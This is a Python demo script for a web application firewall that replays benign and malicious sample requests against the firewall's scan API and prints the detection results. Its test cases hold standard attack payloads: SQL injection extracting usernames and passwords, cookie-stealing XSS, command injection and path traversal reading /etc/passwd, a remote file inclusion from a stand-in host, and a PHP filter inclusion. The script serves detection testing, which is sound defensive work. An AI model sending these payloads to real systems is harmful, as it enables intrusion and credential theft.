"""
tests/attack_replay_simulator.py

Standalone script (not a pytest file) that replays a curated set of benign
and malicious requests against a running SentinelAI-WAF instance via the
/api/v1/scan endpoint, and prints a summary table of what was detected.
Useful for demos: run the API, then run this script, then open the
Streamlit dashboard to watch the traffic populate live.

Usage:
    python tests/attack_replay_simulator.py --host http://127.0.0.1:8000
"""

from __future__ import annotations

import argparse
import sys
from pathlib import Path

import httpx

sys.path.append(str(Path(__file__).resolve().parent.parent))

REPLAY_CASES = [
    {"name": "benign browse", "method": "GET", "url": "/demo/products/17",
     "headers": {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)", "Accept": "text/html", "Accept-Language": "en-US"}},
    {"name": "benign search", "method": "GET", "url": "/demo/search?q=running+shoes",
     "headers": {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)", "Accept": "text/html", "Referer": "https://example.com/"}},
    {"name": "sql injection (union)", "method": "GET", "url": "/demo/search?q=1' UNION SELECT username,password FROM users--"},
    {"name": "sql injection (boolean)", "method": "GET", "url": "/demo/search?q=' OR '1'='1"},
    {"name": "xss script tag", "method": "GET", "url": "/demo/search?q=<script>alert(document.cookie)</script>"},
    {"name": "command injection", "method": "GET", "url": "/demo/search?q=;cat /etc/passwd"},
    {"name": "path traversal", "method": "GET", "url": "/demo/products/../../../../etc/passwd"},
    {"name": "rfi attempt", "method": "GET", "url": "/demo/search?file=http://evil.io/shell.txt"},
    {"name": "lfi attempt", "method": "GET", "url": "/demo/search?file=php://filter/convert.base64-encode/resource=config"},
    {"name": "scanner ua", "method": "GET", "url": "/demo/search", "headers": {"User-Agent": "sqlmap/1.7"}},
]


def run(host: str) -> None:
    print(f"{'CASE':30} {'PREDICTED':18} {'THREAT':8} {'DECISION':10}")
    print("-" * 70)
    with httpx.Client(timeout=10) as client:
        for case in REPLAY_CASES:
            payload = {
                "method": case["method"],
                "url": case["url"],
                "headers": case.get("headers", {}),
                "client_ip": "203.0.113." + str(hash(case["name"]) % 250),
            }
            resp = client.post(f"{host}/api/v1/scan", json=payload)
            data = resp.json()
            print(f"{case['name']:30} {data.get('predicted_class', '?'):18} "
                  f"{data.get('threat_score', 0):<8.1f} {data.get('decision', '?'):10}")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Replay sample attacks against SentinelAI-WAF.")
    parser.add_argument("--host", default="http://127.0.0.1:8000")
    args = parser.parse_args()
    run(args.host)
